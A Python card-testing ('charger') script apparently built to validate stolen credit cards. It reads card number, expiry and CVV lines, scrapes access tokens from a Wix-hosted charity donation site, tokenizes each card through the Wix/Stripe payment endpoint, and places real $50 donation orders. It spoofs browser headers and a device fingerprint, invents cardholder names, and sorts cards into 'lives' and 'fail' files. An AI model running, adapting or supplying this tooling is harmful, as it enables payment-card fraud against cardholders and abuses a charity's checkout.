#!/usr/bin/env python3
from datetime import datetime
import json
import os
import sys
import uuid
import requests

if getattr(sys, "frozen", False):
    BASE_DIR = os.path.dirname(sys.executable)
else:
    BASE_DIR = os.path.dirname(__file__)

DATA_DIR = os.path.join(BASE_DIR, "data") if os.path.exists(os.path.join(BASE_DIR, "data")) else BASE_DIR
os.makedirs(DATA_DIR, exist_ok=True)

LIVES_FILE_50 = os.path.join(DATA_DIR, "lives_stripe_charger_50.txt")
FAIL_FILE_50 = os.path.join(DATA_DIR, "fail_stripe_charger_50.txt")

COSTO_SUCCESS_50 = 5
COSTO_FAIL_50 = 0


def formatear_mes_1_digito(mes_str: str) -> str:
    """Convierte 01-09 a 1-9 y deja 10, 11 y 12 en 2 dígitos."""
    mes_limpio = str(mes_str).strip()
    if mes_limpio.isdigit():
        return str(int(mes_limpio))
    return mes_limpio


def _extraer_lr(texto: str, izq: str, der: str) -> str:
    idx_izq = texto.find(izq)
    if idx_izq == -1:
        return ""
    inicio = idx_izq + len(izq)
    idx_der = texto.find(der, inicio)
    if idx_der == -1:
        return ""
    return texto[inicio:idx_der]


def _texto_limpio(texto: str, max_len: int = 180) -> str:
    """Limpia caracteres no imprimibles o de control para que Telegram no muestre símbolos."""
    if not texto:
        return ""
    limpio = "".join(ch if (ch.isprintable() and ord(ch) < 65533) else " " for ch in texto)
    limpio = " ".join(limpio.split()).strip()
    if len(limpio) > max_len:
        return limpio[:max_len] + "..."
    return limpio


def _resumen_respuesta(resp: requests.Response) -> str:
    """Resume el estado HTTP y el mensaje/JSON limpio de la request."""
    texto_crudo = ""
    try:
        data = resp.json()
        if isinstance(data, dict):
            app_err = ((data.get("details") or {}).get("applicationError") or {})
            partes = [
                str(app_err.get("code") or ""),
                str(data.get("description") or ""),
                str(data.get("message") or ""),
                str(app_err.get("description") or ""),
                str(data.get("completed") if "completed" in data else ""),
            ]
            texto_crudo = " | ".join(p for p in partes if p)
            if not texto_crudo:
                texto_crudo = json.dumps(data, ensure_ascii=False)
        else:
            texto_crudo = str(data)
    except Exception:
        texto_crudo = resp.text or ""

    limpio = _texto_limpio(texto_crudo, max_len=180)
    if limpio:
        return f"HTTP {resp.status_code}: {limpio}"
    return f"HTTP {resp.status_code}"


def procesar_tarjeta_stripe_charger_50(correo, password, linea_cc):
    try:
        cc_partes = linea_cc.split("|")
        cc = cc_partes[0].strip()
        mm = formatear_mes_1_digito(cc_partes[1])
        yyyy = cc_partes[2].strip()
        ccv = cc_partes[3].strip()
        linea_envio = f"{cc}|{mm}|{yyyy}|{ccv}"
    except IndexError:
        return False, "Formato incorrecto en la línea de tarjeta"

    session = requests.Session()
    headers_base_157 = {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/157.0.0.0 Safari/537.36",
        "Accept": "application/json, text/plain, */*",
        "Accept-Language": "es-419,es;q=0.9",
        "Accept-Encoding": "gzip, deflate, br",
        "Sec-Ch-Ua": '"Chromium";v="157", "Not-A.Brand";v="99"',
        "Sec-Ch-Ua-Mobile": "?0",
        "Sec-Ch-Ua-Platform": '"Windows"',
        "Priority": "u=1, i",
    }
    headers_chrome_80 = {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/80.0.3987.149 Safari/537.36",
        "Pragma": "no-cache",
        "Accept": "*/*",
    }

    try:
        # 1. get_token
        resp_tok = session.get(
            "https://www.ecopil.org/_api/v1/access-tokens",
            headers=headers_chrome_80,
            timeout=15
        )
        source_tok = resp_tok.text
        tokencart = _extraer_lr(source_tok, '"intId":-666,"accessToken":"', '"},"')
        tokee4444 = _extraer_lr(source_tok, '"intId":27,"accessToken":"', '"},"')
        if not tokee4444:
            return False, f"No se pudo obtener TOKEE4444 ({_resumen_respuesta(resp_tok)})"

        # 2. GET_TOKEN_FINAL
        calc_payload = json.dumps({"cartId": "8b68ca0b-0467-4859-9d7a-4911045c239c"})
        calc_headers = {
            **headers_base_157,
            "Host": "www.ecopil.org",
            "Content-Length": str(len(calc_payload)),
            "X-Wix-Consistent": "sQrSaQAAAaIegHVb.7cb3358e:5",
            "X-Wix-Bi-Gateway": "environment=js-sdk,package-name=@wix/auto_sdk_ecom_cart-v-2,method-fqn=wix.ecom.cart.v2.CartService.CalculateCart,entity=wix.ecom.v2.cart",
            "Authorization": tokee4444,
            "X-Wix-Linguist": "es|es-mx|true|2f619a52-6386-4e90-ae3c-dbe41a8e00a4",
            "Content-Type": "application/json",
            "Origin": "https://www.ecopil.org",
            "Sec-Fetch-Site": "same-origin",
            "Sec-Fetch-Mode": "cors",
            "Sec-Fetch-Dest": "empty",
            "Referer": "https://www.ecopil.org/_partials/wix-thunderbolt/dist/clientWorker.9c5468d5.bundle.min.js",
        }
        resp_calc = session.post(
            "https://www.ecopil.org/_api/cart-v2/v2/carts/8b68ca0b-0467-4859-9d7a-4911045c239c/calculate",
            headers=calc_headers,
            data=calc_payload,
            timeout=15
        )
        try:
            price_verification_token = resp_calc.json().get("priceVerificationToken", "")
        except Exception:
            price_verification_token = ""

        # 3. GEN_TOKEN_CC
        gen_payload = json.dumps({
            "cvv": ccv,
            "creditCard": {
                "number": cc,
                "expiration": {
                    "month": int(mm),
                    "year": int(yyyy)
                },
                "additionalInformation": {
                    "holderName": "juan perez lopez"
                },
                "billingAddress": {}
            }
        })
        gen_headers = {
            **headers_base_157,
            "Host": "cashier-pci.wixapps.net",
            "Content-Length": str(len(gen_payload)),
            "X-Wix-Brand": "wix",
            "Authorization": tokee4444,
            "Commonconfig": "%7B%22brand%22%3A%22wix%22%2C%22host%22%3A%22VIEWER%22%2C%22BSI%22%3A%226979c8f3-3d07-4e4a-af98-f893132d521c%7C1%22%2C%22siteRevision%22%3A%223213%22%2C%22renderingFlow%22%3A%22NONE%22%2C%22language%22%3A%22es%22%2C%22locale%22%3A%22es-mx%22%2C%22currency%22%3A%22MXN%22%7D",
            "Content-Type": "application/json",
            "Origin": "https://cashier-pci.wixapps.net",
            "Sec-Fetch-Site": "same-origin",
            "Sec-Fetch-Mode": "cors",
            "Sec-Fetch-Dest": "empty",
            "Referer": "https://cashier-pci.wixapps.net/card-form?locale=es&providerId=com.stripe&parentOrigin=https%3A%2F%2Fwww.ecopil.org&msid=390faaee-dafd-48eb-a4bc-38baeef05eb0&visitorId=f185bf8d-ff34-4f1b-b0ef-5e035180e55f&siteOwnerId=0a044b16-e087-4261-a5d3-460a61680769",
            "Connection": "keep-alive",
        }
        resp_gen = session.post(
            "https://cashier-pci.wixapps.net/_api/payment-gateway-web/tokenize/v2/tokens",
            headers=gen_headers,
            data=gen_payload,
            timeout=15
        )
        source_gen = resp_gen.text

        if (
            '{"message":"Unexpected Payments exception","details":{}}' in source_gen
            or '{"message":"Could not parse JSON","details":{}}' in source_gen
        ):
            msg_gen = f"CUSTOM: Payments exception / parse error ({_resumen_respuesta(resp_gen)})"
            with open(FAIL_FILE_50, "a", encoding="utf-8") as f:
                f.write(f"{linea_envio} | {msg_gen}\n")
            return False, msg_gen

        if '{"token":{"token":"' not in source_gen:
            msg_err = _resumen_respuesta(resp_gen)
            with open(FAIL_FILE_50, "a", encoding="utf-8") as f:
                f.write(f"{linea_envio} | {msg_err}\n")
            return False, msg_err

        token_cc = _extraer_lr(source_gen, '{"token":{"token":"', '","')
        if not token_cc:
            msg_err = f"Token CC vacío ({_resumen_respuesta(resp_gen)})"
            with open(FAIL_FILE_50, "a", encoding="utf-8") as f:
                f.write(f"{linea_envio} | {msg_err}\n")
            return False, msg_err

        # 4. get_visitor_id
        idd2 = str(uuid.uuid4())
        resp_vis = session.get(
            f"https://www.ecopil.org/_api/v1/access-tokens?cacheBust={idd2}",
            headers=headers_chrome_80,
            timeout=15
        )
        try:
            visitor_id2 = resp_vis.json().get("visitorId", "")
        except Exception:
            visitor_id2 = ""

        # 5. GET_NAME
        first_name = "Juan"
        last_name = "Perez"
        try:
            resp_name = session.get(
                "https://randomuser.me/api/?nat=es",
                headers=headers_chrome_80,
                timeout=10
            )
            results_name = resp_name.json().get("results", [])
            if results_name:
                nombre_obj = results_name[0].get("name", {})
                first_name = nombre_obj.get("first", first_name)
                last_name = nombre_obj.get("last", last_name)
        except Exception:
            pass

        holder_name = f"{first_name} {last_name}".lower()

        # 6. TOKEN_V2 (payment-details) -> Aquí bota CAPTCHA_REQUIRED si exige token
        pay_details_payload = json.dumps({
            "details": {
                "paymentMethod": "creditCard",
                "billingAddress": {},
                "redirectTarget": "EMBEDDED",
                "installments": 1,
                "card": {
                    "numberToken": token_cc,
                    "securityCodeToken": token_cc,
                    "holderName": holder_name,
                    "expiryMonth": int(mm),
                    "expiryYear": int(yyyy)
                },
                "buyerInfo": {
                    "buyerId": visitor_id2,
                    "buyerLanguage": "es"
                },
                "clientInfo": {
                    "deviceFingerprint": "1fffc3f1c05eca4eb6255ae6ff1d3873"
                }
            }
        })
        pay_details_headers = {
            **headers_base_157,
            "Host": "www.ecopil.org",
            "Content-Length": str(len(pay_details_payload)),
            "X-Wix-Brand": "wix",
            "Authorization": tokee4444,
            "X-Xsrf-Token": "1795808007|b3EcUGuubvvB",
            "Commonconfig": "%7B%22brand%22%3A%22wix%22%2C%22host%22%3A%22VIEWER%22%2C%22BSI%22%3A%226979c8f3-3d07-4e4a-af98-f893132d521c%7C1%22%2C%22siteRevision%22%3A%223213%22%2C%22renderingFlow%22%3A%22NONE%22%2C%22language%22%3A%22es%22%2C%22locale%22%3A%22es-mx%22%2C%22currency%22%3A%22MXN%22%7D",
            "Content-Type": "application/json",
            "Origin": "https://www.ecopil.org",
            "Sec-Fetch-Site": "same-origin",
            "Sec-Fetch-Mode": "cors",
            "Sec-Fetch-Dest": "empty",
            "Referer": "https://www.ecopil.org/checkout?checkoutId=8b68ca0b-0467-4859-9d7a-4911045c239c&successUrl=https%3A%2F%2Fwww.ecopil.org%2Fdonation-thank-you-page%2F%3Forderid%3D%7BorderId%7D%2526campaignid%3D2c882aa1-c6c2-4e62-b524-c300209c357f&contentAppId=333b456e-dd48-4d6b-b32b-9fd48d74e163&contentComponentId=da4e05fc-2a03-44f9-aee6-f6398c5a7cb4&disableContinueShopping=true",
        }
        resp_details = session.post(
            "https://www.ecopil.org/_api/payment-services-web/payments/v2/payment-details",
            headers=pay_details_headers,
            data=pay_details_payload,
            timeout=15
        )
        texto_details = resp_details.text or ""
        if (
            "CAPTCHA_REQUIRED" in texto_details
            or "captchaToken is required" in texto_details
            or resp_details.status_code == 403
        ):
            msg_captcha = f"CAPTCHA REQUIRED ({_resumen_respuesta(resp_details)})"
            with open(FAIL_FILE_50, "a", encoding="utf-8") as f:
                f.write(f"{linea_envio} | {msg_captcha}\n")
            return False, msg_captcha

        try:
            details_id = resp_details.json().get("detailsId", "")
        except Exception:
            details_id = ""
        if not details_id:
            msg_det = f"Sin detailsId ({_resumen_respuesta(resp_details)})"
            with open(FAIL_FILE_50, "a", encoding="utf-8") as f:
                f.write(f"{linea_envio} | {msg_det}\n")
            return False, msg_det

        # 7. CARRO_TOKEN ($50 ONE_TIME)
        cart_payload = json.dumps({
            "cart": {
                "settings": {
                    "lockGiftCard": True,
                    "lockCouponCode": True
                },
                "source": {
                    "channelType": "OTHER_PLATFORM"
                }
            },
            "catalogItems": [
                {
                    "catalogReference": {
                        "appId": "333b456e-dd48-4d6b-b32b-9fd48d74e163",
                        "catalogItemId": "2c882aa1-c6c2-4e62-b524-c300209c357f",
                        "options": {
                            "amount": 50,
                            "frequency": "ONE_TIME"
                        }
                    },
                    "quantity": 1
                }
            ]
        })
        cart_headers = {
            **headers_base_157,
            "Host": "www.ecopil.org",
            "Content-Length": str(len(cart_payload)),
            "X-Wix-Brand": "wix",
            "Authorization": tokencart or tokee4444,
            "Commonconfig": "%7B%22brand%22%3A%22wix%22%2C%22host%22%3A%22VIEWER%22%2C%22BSI%22%3A%224d432572-9526-4dab-b1e7-b4f017dd0b50%7C1%22%2C%22siteRevision%22%3A%223213%22%2C%22renderingFlow%22%3A%22NONE%22%2C%22language%22%3A%22es%22%2C%22locale%22%3A%22es-mx%22%2C%22currency%22%3A%22MXN%22%7D",
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/156.0.0.0 Safari/537.36",
            "X-Wix-Linguist": "es|es-mx|true|390faaee-dafd-48eb-a4bc-38baeef05eb0",
            "Content-Type": "application/json",
            "Origin": "https://www.ecopil.org",
            "Sec-Fetch-Site": "same-origin",
            "Sec-Fetch-Mode": "cors",
            "Sec-Fetch-Dest": "empty",
            "Referer": "https://www.ecopil.org/_partials/wix-thunderbolt/dist/clientWorker.395ab825.bundle.min.js",
        }
        resp_cart = session.post(
            "https://www.ecopil.org/_api/cart-v2/v2/carts",
            headers=cart_headers,
            data=cart_payload,
            timeout=15
        )
        carro_tok = _extraer_lr(resp_cart.text, '{"id":"', '","createdDate"')

        # 8. TESTEAR_CC (place-order)
        place_payload = json.dumps({
            "cartId": carro_tok,
            "priceVerificationToken": price_verification_token,
            "paymentToken": details_id,
            "redirectUrls": {
                "errorUrl": f"https://www.eorg/checkout?checkoutId={carro_tok}&successUrl=https%3A%2F%2Fwww.ecopil.org%2Fdonation-thank-you-page%2F%3Forderid%3D%7BorderId%7D%26campaignid%3D2c882aa1-c6c2-4e62-b524-c300209c357f&contentAppId=333b456e-dd48-4d6b-b32b-9fd48d74e163&contentComponentId=da4e05fc-2a03-44f9-aee6-f6398c5a7cb4&disableContinueShopping=true&redirect=error",
                "cancelUrl": f"https://www.ecopil.org/checkout?checkoutId={carro_tok}&successUrl=https%3A%2F%2Fwww.ecopil.org%2Fdonation-thank-you-page%2F%3Forderid%3D%7BorderId%7D%26campaignid%3D2c882aa1-c6c2-4e62-b524-c300209c357f&contentAppId=333b456e-dd48-4d6b-b32b-9fd48d74e163&contentComponentId=da4e05fc-2a03-44f9-aee6-f6398c5a7cb4&disableContinueShopping=true&redirect=cancel",
                "successUrl": "https://www.ecopil.org/donation-thank-you-page/?orderid={orderId}&campaignid=2c882aa1-c6c2-4e62-b524-c300209c357f",
                "pendingUrl": "https://www.ecopil.org/donation-thank-you-page/?orderid={orderId}&campaignid=2c882aa1-c6c2-4e62-b524-c300209c357f"
            },
            "savePaymentMethod": False,
            "delayCapture": False
        })
        place_headers = {
            **headers_base_157,
            "Host": "www.ecopil.org",
            "Content-Length": str(len(place_payload)),
            "X-Time-Budget": "30000",
            "X-Wix-Bi-Gateway": "environment=js-sdk,package-name=@wix/auto_sdk_ecom_cart-v-2,method-fqn=wix.ecom.cart.v2.CartService.PlaceOrder,entity=wix.ecom.v2.cart",
            "Authorization": tokee4444,
            "X-Wix-Linguist": "es|es-mx|true|2f619a52-6386-4e90-ae3c-dbe41a8e00a4",
            "Content-Type": "application/json",
            "Origin": "https://www.ecopil.org",
            "Sec-Fetch-Site": "same-origin",
            "Sec-Fetch-Mode": "cors",
            "Sec-Fetch-Dest": "empty",
            "Referer": "https://www.ecopil.org/_partials/wix-thunderbolt/dist/clientWorker.9c5468d5.bundle.min.js",
        }
        resp_place = session.post(
            f"https://www.ecopil.org/_api/cart-v2/v2/carts/{carro_tok}/place-order",
            headers=place_headers,
            data=place_payload,
            timeout=20
        )
        source_place = resp_place.text
        detalle_str = _resumen_respuesta(resp_place)

        if (
            '"completed":true}' in source_place.replace(" ", "").lower()
            or '"completed":true' in source_place.lower()
            or "paymentResponseToken" in source_place
        ):
            with open(LIVES_FILE_50, "a", encoding="utf-8") as f:
                f.write(f"{linea_envio} | {detalle_str}\n")
            return True, detalle_str

        with open(FAIL_FILE_50, "a", encoding="utf-8") as f:
            f.write(f"{linea_envio} | {detalle_str}\n")
        return False, detalle_str

    except Exception as e:
        err_msg = f"Error en STRIPE CHARGER $50: {_texto_limpio(str(e), 150)}"
        with open(FAIL_FILE_50, "a", encoding="utf-8") as f:
            f.write(f"{linea_cc} | {err_msg}\n")
        return False, err_msg
